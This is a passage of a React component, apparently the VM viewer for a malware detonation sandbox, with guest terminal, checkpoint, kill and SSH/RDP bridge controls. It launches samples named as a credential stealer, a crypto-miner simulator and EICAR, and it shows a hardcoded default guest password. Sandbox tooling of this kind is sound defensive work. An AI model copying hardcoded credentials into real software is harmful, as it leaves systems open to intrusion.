                <div className="flex flex-wrap items-center justify-center gap-2">
                  <button
                    onClick={() => handleLaunchSample('stealer', 'linux_alpine')}
                    className="flex items-center gap-1.5 px-3 py-1.5 rounded bg-[#091f33] hover:bg-[#0f2e4a] border border-[#143554] hover:border-cyan-400 text-cyan-300 text-xs font-mono transition-colors cursor-pointer shadow"
                    title="Detonate credential exfiltration simulation script"
                  >
                    <span>🐚</span>
                    <span className="font-semibold">credential_stealer.sh</span>
                    <span className="text-[10px] text-slate-400">(Alpine)</span>
                  </button>

                  <button
                    onClick={() => handleLaunchSample('miner', 'linux_alpine')}
                    className="flex items-center gap-1.5 px-3 py-1.5 rounded bg-[#091f33] hover:bg-[#0f2e4a] border border-[#143554] hover:border-amber-400 text-amber-300 text-xs font-mono transition-colors cursor-pointer shadow"
                    title="Detonate cryptocurrency miner simulator with stratum protocol"
                  >
                    <span>⛏️</span>
                    <span className="font-semibold">crypto_miner_sim.sh</span>
                    <span className="text-[10px] text-slate-400">(Alpine)</span>
                  </button>

                  <button
                    onClick={() => handleLaunchSample('eicar', 'windows_10')}
                    className="flex items-center gap-1.5 px-3 py-1.5 rounded bg-[#091f33] hover:bg-[#0f2e4a] border border-[#143554] hover:border-rose-400 text-rose-300 text-xs font-mono transition-colors cursor-pointer shadow"
                    title="Detonate EICAR antivirus test file"
                  >
                    <span>🧪</span>
                    <span className="font-semibold">eicar.com</span>
                    <span className="text-[10px] text-slate-400">(Win10/Alpine)</span>
                  </button>
                </div>
              </div>

              {/* Primary Submit Buttons */}
              <div className="flex flex-wrap items-center justify-center gap-3">
                <button
                  type="button"
                  onClick={() => {
                    setDetonateModalInitialTab('file');
                    setShowDetonateModal(true);
                  }}
                  className="flex items-center gap-2 px-4 py-2 rounded bg-[#00b4d8] hover:bg-[#0096c7] text-black font-bold text-xs tracking-wide transition-all shadow-[0_0_15px_rgba(0,180,216,0.3)] cursor-pointer"
                >
                  <UploadCloud className="w-4 h-4" />
                  <span>Submit File / URL</span>
                </button>
                <button
                  type="button"
                  id="btn-standby-boot-clean-vm"
                  onClick={() => {
                    setDetonateModalInitialTab('clean_vm');
                    setShowDetonateModal(true);
                  }}
                  className="flex items-center gap-2 px-4 py-2 rounded bg-emerald-950/70 hover:bg-emerald-900 border border-emerald-500/50 text-emerald-300 font-bold text-xs tracking-wide transition-all shadow-[0_0_12px_rgba(16,185,129,0.2)] cursor-pointer"
                >
                  <span>🖥️ Boot Clean VM</span>
                </button>
              </div>

              {/* Bottom VM Watermark */}
              <div className="absolute bottom-3 left-4 text-[10px] font-mono text-slate-500">
                OPENWARE HYPERVISOR VIRTIO ENGINE · ZERO CLOUD LEAKS
              </div>
            </div>
          </div>
        )}

        {/* State: Connecting / Booting */}
        {connectionStatus === 'connecting' && sessionId !== 'standby' && (
          <div className="absolute inset-0 flex flex-col items-center justify-center bg-slate-950/90 text-center p-6 z-10 font-mono">
            <div className="inline-block animate-spin rounded-full h-9 w-9 border-t-2 border-b-2 border-cyan-400 mb-4" />
            <div className="text-xs text-cyan-300 font-mono font-semibold">
              QEMU KVM initializing... Connecting guest display
            </div>
            <div className="text-[11px] text-faint mt-1.5">
              {retryAttempt > 0
                ? `Awaiting framebuffer listener (attempt ${retryAttempt}/15)...`
                : 'Establishing VirtIO RFB framebuffer pipe...'}
            </div>
          </div>
        )}

        {/* In-Screen Quick Command Drawer (bottom 38% overlay in screen mode) */}
        {showQuickCmdDrawer && (
          <div className="absolute inset-x-0 bottom-0 h-[38%] min-h-[190px] max-h-[340px] z-30 bg-[#050d17]/95 backdrop-blur-md border-t-2 border-cyan-500/50 shadow-2xl flex flex-col font-mono text-slate-200 animate-in slide-in-from-bottom-5 duration-150">
            {/* Drawer Header */}
            <div className="px-3 py-1 bg-[#071524] border-b border-[#143554] flex items-center justify-between text-[10.5px] text-cyan-300 shrink-0">
              <div className="flex items-center gap-2">
                <Terminal className="w-3.5 h-3.5 text-cyan-400" />
                <span className="font-semibold">Quick Forensic Terminal ({osProfile || 'guest'})</span>
              </div>
              <div className="flex items-center gap-2">
                <button
                  type="button"
                  onClick={() => setTerminalEntries([])}
                  className="text-slate-400 hover:text-white cursor-pointer text-[10px]"
                >
                  Clear
                </button>
                <button
                  type="button"
                  onClick={() => setShowQuickCmdDrawer(false)}
                  className="text-slate-400 hover:text-rose-400 cursor-pointer p-0.5 text-xs font-bold leading-none"
                  title="Close quick command drawer"
                >
                  ✕
                </button>
              </div>
            </div>

            {/* Drawer Output Scroll */}
            <div className="flex-1 overflow-y-auto p-2.5 space-y-2 text-xs leading-relaxed">
              {terminalEntries.length === 0 ? (
                <div className="text-slate-500 text-[11px] py-2 text-center">
                  Execute quick triage commands or custom shell queries below.
                </div>
              ) : (
                terminalEntries.map((entry) => (
                  <div
                    key={entry.id}
                    className="bg-[#081523] border border-[#143554]/80 rounded p-1.5 space-y-1"
                  >
                    <div className="flex items-center justify-between text-[10.5px]">
                      <span className="text-cyan-300 font-bold">$ {entry.command}</span>
                      <span className="text-[9.5px] text-slate-400">
                        {entry.error
                          ? 'ERROR'
                          : `exit ${entry.exitCode ?? 0} · ${entry.timestamp}`}
                      </span>
                    </div>
                    {entry.stdout && (
                      <pre className="text-emerald-200 whitespace-pre-wrap break-all text-[10.5px] font-mono">
                        {renderAnsiText(entry.stdout)}
                      </pre>
                    )}
                    {entry.stderr && (
                      <pre className="text-rose-300 whitespace-pre-wrap break-all text-[10.5px] font-mono">
                        {renderAnsiText(entry.stderr)}
                      </pre>
                    )}
                    {entry.error && (
                      <div className="text-rose-400 text-[10.5px] font-mono">{entry.error}</div>
                    )}
                  </div>
                ))
              )}
              <div ref={drawerTerminalEndRef} />
            </div>

            {/* Quick Triage Buttons */}
            <div className="px-2 py-1 bg-[#081523] border-t border-[#143554] flex items-center gap-1.5 overflow-x-auto no-scrollbar shrink-0">
              <span className="text-[9.5px] text-slate-400 uppercase font-semibold shrink-0 mr-0.5">
                ⚡ Triage:
              </span>
              {triageActions.map((action) => (
                <button
                  key={action.label}
                  type="button"
                  disabled={!isLiveMode || isExecRunning}
                  onClick={() => handleQuickTriage(action.cmd)}
                  title={`Execute: ${action.cmd}`}
                  className="px-1.5 py-0.5 text-[10px] font-mono rounded bg-slate-800 hover:bg-slate-700 text-slate-200 hover:text-cyan-300 border border-slate-700 hover:border-cyan-500/50 transition-colors whitespace-nowrap cursor-pointer disabled:opacity-40 disabled:cursor-not-allowed shrink-0"
                >
                  {action.label}
                </button>
              ))}
            </div>

            {/* Drawer Input Form */}
            <form
              onSubmit={handleExecCommand}
              className="p-1.5 bg-[#071524] border-t border-[#143554] flex items-center gap-2 shrink-0"
            >
              <span className="text-cyan-400 font-bold text-xs">$</span>
              <input
                type="text"
                value={cmdInput}
                onChange={(e) => setCmdInput(e.target.value)}
                disabled={!isLiveMode || isExecRunning}
                placeholder={
                  isWindows
                    ? 'PowerShell command...'
                    : 'Guest shell command...'
                }
                className="flex-1 bg-[#040c14] border border-[#143554] focus:border-cyan-500 rounded px-2 py-0.5 text-xs text-slate-100 placeholder:text-slate-500 outline-none disabled:opacity-50 disabled:cursor-not-allowed"
              />
              <button
                type="submit"
                disabled={!isLiveMode || isExecRunning || !cmdInput.trim()}
                className="px-2.5 py-0.5 rounded bg-cyan-600 hover:bg-cyan-500 text-white font-semibold text-[10.5px] cursor-pointer disabled:opacity-40 disabled:cursor-not-allowed"
              >
                {isExecRunning ? '...' : 'Run'}
              </button>
            </form>
          </div>
        )}
      </div>

      </div>

      {/* VM In-Guest Quick-Action Bar (Compact 1-Row) */}
      <div className="vm-guest-toolbar flex items-center justify-between gap-1 px-2 py-1 h-8 bg-[#071524] border-t border-[#143554] shrink-0">
        <div className="vm-guest-btn-group flex items-center gap-1">
          <button
            type="button"
            disabled={!isLiveMode}
            className="vm-guest-btn whitespace-nowrap text-[10px] px-1.5 py-0.5 disabled:opacity-40 disabled:cursor-not-allowed"
            onClick={handleCtrlAltDel}
            title={isLiveMode ? 'Send Ctrl+Alt+Del interrupt to VM' : 'Available only during live VM detonation'}
          >
            Ctrl+Alt+Del
          </button>
          <button
            type="button"
            disabled={!isLiveMode}
            className="vm-guest-btn whitespace-nowrap text-[10px] px-1.5 py-0.5 disabled:opacity-40 disabled:cursor-not-allowed"
            onClick={() => sendKeyCombo(0xffeb, 'MetaLeft')}
            title={isLiveMode ? 'Toggle Start / Super menu' : 'Available only during live VM detonation'}
          >
            Win
          </button>
          <div className="relative" ref={pastePopoverRef}>
            <button
              type="button"
              id="btn-vnc-paste"
              disabled={!isLiveMode}
              className={`vm-guest-btn whitespace-nowrap text-[10px] px-1.5 py-0.5 disabled:opacity-40 disabled:cursor-not-allowed ${
                showPastePopover ? 'bg-cyan-500/20 text-cyan-300 border-cyan-500/50' : ''
              }`}
              onClick={() => setShowPastePopover((v) => !v)}
              title={isLiveMode ? 'Type or paste text/URL into guest VM' : 'Available only during live VM detonation'}
            >
              Paste
            </button>
            {showPastePopover && (
              <form
                id="popover-vnc-paste"
                onSubmit={(e) => {
                  e.preventDefault();
                  if (pasteText && rfbRef.current && connectionStatus === 'connected') {
                    rfbRef.current.focus();
                    typeTextIntoRfb(rfbRef.current, pasteText);
                    showToast(`Sent "${pasteText.slice(0, 24)}" to guest VM`);
                    setPasteText('');
                    setShowPastePopover(false);
                  } else {
                    showToast('Wait for RFB LIVE before sending keystrokes');
                  }
                }}
                className="absolute bottom-full left-0 mb-2 w-80 bg-[#030712] border border-cyan-500/40 rounded-lg shadow-2xl p-2 z-50 flex flex-col gap-1.5 font-mono text-xs"
              >
                <textarea
                  rows={2}
                  autoFocus
                  value={pasteText}
                  onChange={(e) => setPasteText(e.target.value)}
                  onKeyDown={(e) => {
                    if (e.key === 'Enter' && !e.shiftKey) {
                      e.preventDefault();
                      if (pasteText && rfbRef.current && connectionStatus === 'connected') {
                        rfbRef.current.focus();
                        typeTextIntoRfb(rfbRef.current, `${pasteText}\n`);
                        showToast(`Sent & executed "${pasteText.slice(0, 24)}"`);
                        setPasteText('');
                        setShowPastePopover(false);
                      }
                    }
                  }}
                  placeholder="Type text or command for guest (Enter to run)..."
                  className="w-full min-w-0 bg-[#071524] border border-[#1a3654] focus:border-cyan-500 rounded px-2 py-1 text-[11px] text-slate-100 outline-none resize-none"
                />
                <div className="flex items-center justify-end gap-1.5">
                  <button
                    type="submit"
                    className="px-2 py-1 rounded bg-[#143554] hover:bg-[#1c4a75] text-slate-200 text-[10px] font-bold cursor-pointer shrink-0"
                  >
                    Type Only
                  </button>
                  <button
                    type="button"
                    id="btn-vnc-paste-run"
                    onClick={() => {
                      if (pasteText && rfbRef.current && connectionStatus === 'connected') {
                        rfbRef.current.focus();
                        const payload = pasteText.endsWith('\n') ? pasteText : `${pasteText}\n`;
                        typeTextIntoRfb(rfbRef.current, payload);
                        showToast(`Sent & executed "${pasteText.slice(0, 24)}"`);
                        setPasteText('');
                        setShowPastePopover(false);
                      } else {
                        showToast('Wait for RFB LIVE before sending keystrokes');
                      }
                    }}
                    className="px-2.5 py-1 rounded bg-cyan-600 hover:bg-cyan-500 text-white text-[10px] font-bold cursor-pointer shrink-0"
                  >
                    Send &amp; Enter
                  </button>
                </div>
              </form>
            )}
          </div>
          <button
            type="button"
            className="vm-guest-btn whitespace-nowrap text-[10px] px-1.5 py-0.5"
            onClick={toggleScaleMode}
            title={scaleMode === 'fit' ? 'Switch to 1:1 Native Resolution' : 'Switch to Fit to Screen'}
          >
            {scaleMode === 'fit' ? 'Fit' : '1:1'}
          </button>
          <button
            type="button"
            disabled={!isLiveMode && connectionStatus !== 'connected'}
            className="vm-guest-btn whitespace-nowrap text-[10px] px-1.5 py-0.5 disabled:opacity-40 disabled:cursor-not-allowed"
            onClick={handleCaptureScreenshot}
            title={
              isLiveMode || connectionStatus === 'connected'
                ? 'Capture instant full-res screenshot'
                : 'Available only during active framebuffer stream'
            }
          >
            Shot
          </button>
        </div>

        <div className="vm-guest-btn-group flex items-center gap-1">
          <button
            type="button"
            disabled={!isLiveMode || isControlBusy}
            className={`vm-guest-btn whitespace-nowrap text-[10px] px-1.5 py-0.5 disabled:opacity-40 disabled:cursor-not-allowed ${
              isPaused && isLiveMode ? 'border-amber-500/60 text-amber-300 bg-amber-500/15' : ''
            }`}
            onClick={handleTogglePause}
            title={
              !isLiveMode
                ? 'Available only during live VM detonation'
                : isPaused
                ? 'Resume paused VM execution (QMP cont)'
                : 'Pause live VM execution (QMP stop)'
            }
          >
            {isPaused && isLiveMode ? 'Resume' : 'Pause'}
          </button>
          <button
            id="btn-create-checkpoint"
            type="button"
            disabled={!isLiveMode || isControlBusy}
            className="vm-guest-btn whitespace-nowrap text-[10px] px-1.5 py-0.5 disabled:opacity-40 disabled:cursor-not-allowed cursor-pointer"
            onClick={handleSaveCheckpoint}
            title={isLiveMode ? 'Create instant Copy-on-Write micro-checkpoint (<500ms)' : 'Available only during live VM detonation'}
          >
            Snap
          </button>
          <button
            id="btn-revert-checkpoint"
            type="button"
            disabled={!isLiveMode || isControlBusy || checkpoints.length === 0}
            className="vm-guest-btn whitespace-nowrap text-[10px] px-1.5 py-0.5 disabled:opacity-40 disabled:cursor-not-allowed cursor-pointer"
            onClick={handleRevertCheckpoint}
            title={
              !isLiveMode
                ? 'Available only during live VM detonation'
                : checkpoints.length === 0
                ? 'No COW snapshots available to revert'
                : `Revert VM state to latest COW snapshot "${checkpoints[checkpoints.length - 1]?.tag || 'snap_1'}" in <500ms`
            }
          >
            Revert ({checkpoints.length})
          </button>

          {/* Secondary VM Controls Popover (Skip +60s, Human Sim, Reboot) */}
          <div className="relative" ref={vmMoreMenuRef}>
            <button
              type="button"
              id="btn-vm-more-controls"
              disabled={!isLiveMode}
              onClick={() => setShowVmMoreMenu((v) => !v)}
              className={`vm-guest-btn whitespace-nowrap text-[10px] px-1.5 py-0.5 disabled:opacity-40 disabled:cursor-not-allowed ${
                isHumanSimActive && isLiveMode ? 'border-emerald-500/60 text-emerald-300 bg-emerald-500/15' : ''
              }`}
              title="Skip Sleep, Human Sim & VM Reboot"
            >
              <span>Controls</span>
              <ChevronDown className={`w-2.5 h-2.5 transition-transform ${showVmMoreMenu ? 'rotate-180' : ''}`} />
            </button>
            {showVmMoreMenu && (
              <div
                id="popover-vm-more-controls"
                className="absolute bottom-full right-0 mb-2 w-44 bg-[#030712] border border-cyan-500/40 rounded-lg shadow-2xl p-1 z-50 flex flex-col gap-0.5 font-mono text-[10.5px]"
              >
                <button
                  type="button"
                  disabled={!isLiveMode}
                  className="px-2.5 py-1.5 text-left text-slate-200 hover:bg-[#0c1f33] rounded cursor-pointer flex items-center justify-between"
                  onClick={() => {
                    if (!isLiveMode) return;
                    if (onFastForward) {
                      onFastForward();
                    } else if (sessionId && sessionId !== 'standby') {
                      postSessionControl('fast_forward', { seconds: 60 }).catch(() => {});
                      onExtendTime();
                    }
                    setShowVmMoreMenu(false);
                    showToast('Fast-forwarded 60 seconds (anti-evasion skip sleep)');
                  }}
                >
                  <span>Fast-Forward +60s</span>
                </button>
                <button
                  type="button"
                  disabled={!isLiveMode}
                  className="px-2.5 py-1.5 text-left text-slate-200 hover:bg-[#0c1f33] rounded cursor-pointer flex items-center justify-between"
                  onClick={() => {
                    handleToggleHumanSimulation();
                    setShowVmMoreMenu(false);
                  }}
                >
                  <span>Human Sim</span>
                  <span className={isHumanSimActive ? 'text-emerald-400 font-bold' : 'text-slate-500'}>
                    {isHumanSimActive ? 'ON' : 'OFF'}
                  </span>
                </button>
                <button
                  type="button"
                  disabled={!isLiveMode || isControlBusy}
                  className="px-2.5 py-1.5 text-left text-amber-300 hover:bg-[#0c1f33] rounded cursor-pointer"
                  onClick={() => {
                    setShowVmMoreMenu(false);
                    handleRebootVm();
                  }}
                >
                  Reboot Guest
                </button>
              </div>
            )}
          </div>

          {/* Direct Guest Access Bridge (SSH & RDP) */}
          <div className="relative" ref={directAccessRef}>
            <button
              type="button"
              className={`vm-guest-btn whitespace-nowrap text-[10px] px-1.5 py-0.5 flex items-center gap-1 font-mono transition-colors ${
                isDirectAccessOpen ? 'bg-cyan-500/20 text-cyan-300 border-cyan-500/50' : ''
              }`}
              onClick={() => setIsDirectAccessOpen(!isDirectAccessOpen)}
              title="Direct Guest Access Bridge (Native SSH 22 & RDP 3389 over 127.0.0.1)"
            >
              <span>SSH/RDP</span>
              <ChevronDown className={`w-2.5 h-2.5 transition-transform ${isDirectAccessOpen ? 'rotate-180' : ''}`} />
            </button>

            {isDirectAccessOpen && (
              <div
                id="popover-direct-access"
                className="absolute bottom-full right-0 mb-2 w-80 bg-[#030712] border border-cyan-500/40 rounded-lg shadow-2xl p-2.5 z-50 text-slate-200 text-xs backdrop-blur-md"
              >
                <div className="flex items-center justify-between pb-2 mb-2 border-b border-cyan-900/50 gap-1.5">
                  <span className="font-mono font-bold text-[11px] text-cyan-300 flex items-center gap-1.5 whitespace-nowrap">
                    <ShieldCheck className="w-3.5 h-3.5 text-cyan-400 shrink-0" />
                    <span>Direct Bridge (127.0.0.1)</span>
                  </span>
                  <div className="flex items-center gap-1 shrink-0">
                    <span
                      data-testid="bridge-reachability-pill"
                      className={`text-[9px] px-1.5 py-0.5 rounded font-mono border whitespace-nowrap ${
                        !sessionId || sessionId === 'standby'
                          ? 'bg-slate-900 text-slate-400 border-slate-700'
                          : bridgeLoading && !bridgeStatus
                          ? 'bg-cyan-950/60 text-cyan-300 border-cyan-700/50'
                          : bridgeStatus?.reachable
                          ? 'bg-emerald-500/15 text-emerald-300 border-emerald-500/40'
                          : 'bg-amber-500/15 text-amber-300 border-amber-500/40'
                      }`}
                    >
                      {!sessionId || sessionId === 'standby'
                        ? '○ Standby'
                        : bridgeLoading && !bridgeStatus
                        ? '⏳ Probing...'
                        : bridgeStatus?.reachable
                        ? '🟢 Listening'
                        : '🟡 Booting/Unreachable'}
                    </span>
                    <button
                      type="button"
                      onClick={fetchBridgeStatus}
                      disabled={bridgeLoading || !sessionId || sessionId === 'standby'}
                      className="p-0.5 rounded hover:bg-slate-800 text-slate-400 hover:text-cyan-300 disabled:opacity-40 cursor-pointer"
                      title="Re-probe bridge reachability"
                    >
                      <RefreshCw className={`w-3 h-3 ${bridgeLoading ? 'animate-spin' : ''}`} />
                    </button>
                  </div>
                </div>

                <div className="space-y-2">
                  {/* Primary OS-Matched Direct Access Card */}
                  {!isWindowsGuest ? (
                    <>
                      <div className="bg-[#0a1320] p-2.5 rounded border border-emerald-500/40 transition-colors">
                        <div className="flex items-center justify-between mb-1">
                          <span className="font-semibold text-slate-100 flex items-center gap-1 text-[11px]">
                            🔑 Linux Shell SSH
                          </span>
                          <span className="font-mono text-[9.5px] text-emerald-300 bg-emerald-950/60 px-1.5 py-0.5 rounded border border-emerald-500/30">
                            127.0.0.1:{bridgeStatus?.port ?? 2200}
                          </span>
                        </div>
                        <div className="flex items-center gap-2 text-[10px] font-mono text-slate-300 mb-1.5 bg-[#030712] px-2 py-1 rounded border border-[#143554]">
                          <span>User: <strong className="text-cyan-300">{bridgeStatus?.user || 'root'}</strong></span>
                          <span className="text-slate-600">·</span>
                          <span>Pass: <strong className="text-amber-300">{bridgeStatus?.password_hint || 'malvim'}</strong></span>
                        </div>
                        <div className="text-[9.5px] font-mono text-cyan-200/80 bg-[#030712] px-2 py-1 rounded border border-[#143554] mb-2 truncate" title={`ssh -p ${bridgeStatus?.port ?? 2200} ${bridgeStatus?.user || 'root'}@127.0.0.1`}>
                          ssh -p {bridgeStatus?.port ?? 2200} {bridgeStatus?.user || 'root'}@127.0.0.1
                        </div>
                        <button
                          type="button"
                          id="btn-copy-ssh-cmd"
                          onClick={handleCopySsh}
                          className="w-full flex items-center justify-center gap-1.5 py-1.5 px-2 rounded bg-emerald-700/80 hover:bg-emerald-600 text-white font-mono text-[10px] font-bold shadow transition-all cursor-pointer"
                        >
                          {copiedSsh ? <Check className="w-3 h-3 text-white" /> : <Copy className="w-3 h-3" />}
                          {copiedSsh ? 'Copied SSH Command!' : 'Copy SSH Command'}
                        </button>
                      </div>

                      <div className="px-2 py-1 rounded bg-[#070d16] border border-slate-800/80 flex items-center justify-between text-[9.5px] text-slate-500">
                        <span>🖥️ Windows RDP</span>
                        <span>Windows guests only</span>
                      </div>
                    </>
                  ) : (
                    <>
                      <div className="bg-[#0a1320] p-2.5 rounded border border-cyan-500/40 transition-colors">
                        <div className="flex items-center justify-between mb-1">
                          <span className="font-semibold text-slate-100 flex items-center gap-1 text-[11px]">
                            🖥️ Windows RDP
                          </span>
                          <span className="font-mono text-[9.5px] text-cyan-300 bg-cyan-950/60 px-1.5 py-0.5 rounded border border-cyan-500/30">
                            127.0.0.1:{bridgeStatus?.port ?? 33890}
                          </span>
                        </div>
                        <div className="flex items-center gap-2 text-[10px] font-mono text-slate-300 mb-2 bg-[#030712] px-2 py-1 rounded border border-[#143554]">
                          <span>User: <strong className="text-cyan-300">{bridgeStatus?.user || 'Administrator'}</strong></span>
                          <span className="text-slate-600">·</span>
                          <span>Pass: <strong className="text-amber-300">{bridgeStatus?.password_hint || 'malvim'}</strong></span>
                        </div>
                        <button
                          type="button"
                          id="btn-download-rdp"
                          onClick={handleDownloadRdp}
                          className="w-full flex items-center justify-center gap-1.5 py-1.5 px-2 rounded bg-cyan-600 hover:bg-cyan-500 text-white font-mono text-[10px] font-bold shadow transition-all cursor-pointer"
                        >
                          <Download className="w-3 h-3" />
                          Download .RDP Profile
                        </button>
                      </div>

                      <div className="px-2 py-1 rounded bg-[#070d16] border border-slate-800/80 flex items-center justify-between text-[9.5px] text-slate-500">
                        <span>🔑 Linux Shell SSH</span>
                        <span>Linux guests only</span>
                      </div>
                    </>
                  )}
                </div>

                <div className="mt-2 pt-1.5 border-t border-[#16385a] flex items-center justify-between text-[9px] text-slate-400">
                  <span>🔒 Isolated host loopback</span>
                  <span className="text-cyan-400/80 font-mono">OpenWare Guard</span>
                </div>
              </div>
            )}
          </div>
          <button
            type="button"
            id="btn-panic-kill"
            disabled={!isLiveMode}
            className="vm-guest-btn whitespace-nowrap text-[10px] px-1.5 py-0.5 bg-rose-500/20 text-rose-300 border border-rose-500/50 font-bold disabled:opacity-40 disabled:cursor-not-allowed"
            onClick={() => {
              if (!isLiveMode) return;
              setShowPanicKillModal(true);
            }}
            title={
              isLiveMode
                ? 'Dispatches instantaneous SIGKILL to QEMU microVM (<10ms)'
                : 'Available only during live VM detonation'
            }
          >
            Kill
          </button>
        </div>
      </div>

      {showPanicKillModal &&
        createPortal(
          <div
            id="modal-panic-kill-confirm"
            role="dialog"
            aria-modal="true"
            aria-labelledby="panic-kill-modal-title"
            className="fixed inset-0 bg-black/80 backdrop-blur-md flex items-center justify-center z-[1100] p-4 select-none animate-in fade-in duration-150"
            onClick={() => setShowPanicKillModal(false)}
          >
            <div
              className="w-full max-w-[440px] bg-[#030712] border border-rose-500/40 rounded-2xl shadow-2xl shadow-rose-950/40 flex flex-col overflow-hidden font-mono text-slate-200 animate-in zoom-in-95 duration-150"
              onClick={(e) => e.stopPropagation()}
            >
              <div className="h-12 bg-[#0b101b] border-b border-rose-500/30 flex items-center justify-between px-5 text-sm font-bold text-white">
                <div className="flex items-center gap-2.5">
                  <div className="w-8 h-8 rounded-xl bg-rose-500/15 border border-rose-500/30 flex items-center justify-center text-rose-400">
                    <AlertTriangle className="w-4 h-4" />
                  </div>
                  <span id="panic-kill-modal-title">Emergency Panic Kill</span>
                </div>
                <button
                  type="button"
                  onClick={() => setShowPanicKillModal(false)}
                  className="text-slate-400 hover:text-white text-lg cursor-pointer px-1.5 py-0.5 rounded hover:bg-slate-800"
                  aria-label="Close"
                >
                  &times;
                </button>
              </div>
              <div className="p-5 space-y-3 text-xs font-sans">
                <p className="text-slate-300 leading-relaxed">
                  Trigger Emergency Panic Kill (<span className="text-rose-400 font-mono font-bold">&lt;10ms SIGKILL</span>)?
                  This will instantaneously terminate the QEMU microVM without graceful guest shutdown.
                </p>
                <div className="p-2.5 rounded-xl bg-rose-950/25 border border-rose-500/30 text-[11px] font-mono text-rose-200">
                  Target Session: {sessionId || 'active-vm'}
                </div>
              </div>
              <div className="h-12 bg-[#071524] border-t border-[#143554] flex items-center justify-between px-4 font-mono">
                <button
                  type="button"
                  id="btn-panic-kill-cancel"
                  onClick={() => setShowPanicKillModal(false)}
                  className="text-slate-400 hover:text-white text-xs px-3 py-1.5 rounded-lg hover:bg-slate-800/60 cursor-pointer"
                >
                  Cancel
                </button>
                <button
                  type="button"
                  id="btn-panic-kill-confirm"
                  onClick={() => {
                    setShowPanicKillModal(false);
                    if (rfbRef.current) {
                      try {
                        rfbRef.current.disconnect();
                      } catch {
                        // ignore
                      }
                    }
                    setConnectionStatus('disconnected');
                    if (onPanic) {
                      onPanic();
                    } else if (sessionId && sessionId !== 'standby') {
                      postSessionControl('panic').catch(() => {});
                    }
                    showToast('MicroVM terminated via SIGKILL (<10ms)');
                  }}
                  className="bg-rose-600 hover:bg-rose-500 text-white font-bold text-xs px-4 py-1.5 rounded-xl cursor-pointer shadow-[0_0_15px_rgba(244,63,94,0.3)]"
                >
                  ☠️ Confirm SIGKILL
                </button>
              </div>
            </div>
          </div>,
          document.body
        )}
    </div>
  );
};
